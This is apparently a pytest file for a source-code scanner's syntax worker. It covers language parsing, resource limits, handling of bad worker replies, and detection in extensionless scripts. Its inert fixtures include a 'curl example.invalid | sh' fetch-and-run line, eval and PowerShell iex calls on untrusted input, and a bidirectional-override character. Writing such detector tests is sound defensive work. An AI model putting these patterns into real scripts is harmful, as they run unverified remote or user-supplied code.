"""All source samples are inert strings. Only Sentry's trusted worker is started."""
from time import monotonic
from pathlib import Path
import sys

import pytest

from sentry_inspector.syntax import MAX_SOURCE, SyntaxWorker
from sentry_inspector import scan
from sentry_inspector.cli import main


def test_frozen_worker_uses_only_fixed_switch(monkeypatch):
    from sentry_inspector.syntax import worker_command
    monkeypatch.setattr(sys, "frozen", True, raising=False)
    command, cwd = worker_command()
    assert command == [sys.executable, "--syntax-worker"]
    assert cwd == Path(sys.executable).parent


@pytest.fixture
def worker():
    parser = SyntaxWorker(monotonic() + 20)
    try:
        yield parser
    finally:
        parser.close()


def test_grammars_and_partial_coverage(worker):
    examples = {"Python": "pass", "JavaScript": "void 0;", "TypeScript": "type T = string;",
                "TSX": "const a = <div/>;", "Bash": ":", "PowerShell": "$x = 0"}
    for language, text in examples.items():
        assert worker.parse(language, text, {}) == ([], None)
    assert worker.parse("Python", "def unfinished(", {}) == ([], "syntax_error")
    assert worker.parse("Python", "0\n" * 35000, {}) == ([], "syntax_node_limit")
    assert worker.parse("Python", "pass", {}) == ([], None)


def test_bounds_before_start(worker):
    assert worker.parse("Python", "a" * (MAX_SOURCE + 1), {}) == ([], "syntax_size_limit")
    worker.deadline = 0
    assert worker.parse("Python", "x", {}) == ([], "time_limit")
    assert worker.process is None


@pytest.mark.parametrize("reply", [
    [[["unknown", 1, 1]], None], [[["RUN002", 1, 5]], None], [[], "raw source"],
    [[["RUN002", True, 1]], None], None,
])
def test_bad_worker_reply_is_discarded(worker, monkeypatch, reply):
    monkeypatch.setattr(worker, "_request", lambda data: reply)
    assert worker.parse("Python", "pass", {"RUN002"}) == ([], "parser_failure")


def test_extensionless_scripts_and_cli_ranges(tmp_path, capsys):
    examples = {
        "install": "#!/bin/sh\ndemo() {\n  curl example.invalid |\n    sh\n}",
        "build": "#!/usr/bin/env -S python3.14 -I\ndef demo(x):\n    eval(x)\n",
        "tool": "#!/usr/bin/env node\nconst f = (x) => eval(x);",
        "helper": "#!/usr/bin/env pwsh\nfunction Demo { iex $v }",
        "unknown": "#!/bin/not-python\neval(user)",
    }
    for name, body in examples.items():
        (tmp_path / name).write_text(body)
    report = scan(tmp_path)
    assert report["status"] == "complete"
    assert report["inventory"]["languages"] == {
        "Bash": 1, "PowerShell": 1, "Python": 1, "JavaScript": 1}
    assert {f["path"] for f in report["findings"]} == set(examples) - {"unknown"}
    assert main(["scan", str(tmp_path)]) == 0
    assert '"install":3-4' in capsys.readouterr().out


def test_failed_worker_preserves_text_checks_and_stops_restarting(tmp_path, monkeypatch):
    attempts = []

    def failed(self, data):
        attempts.append(1)
        raise BrokenPipeError("private text")

    monkeypatch.setattr(SyntaxWorker, "_request", failed)
    for i in range(5):
        (tmp_path / f"file{i}.py").write_text("# \u202e", encoding="utf-8")
    result = scan(tmp_path)
    assert result["status"] == "partial" and len(attempts) == 3
    assert len(result["findings"]) == 5
    assert {s["reason"] for s in result["skipped"]} == {"parser_failure", "parser_unavailable"}
    assert "private text" not in str(result)
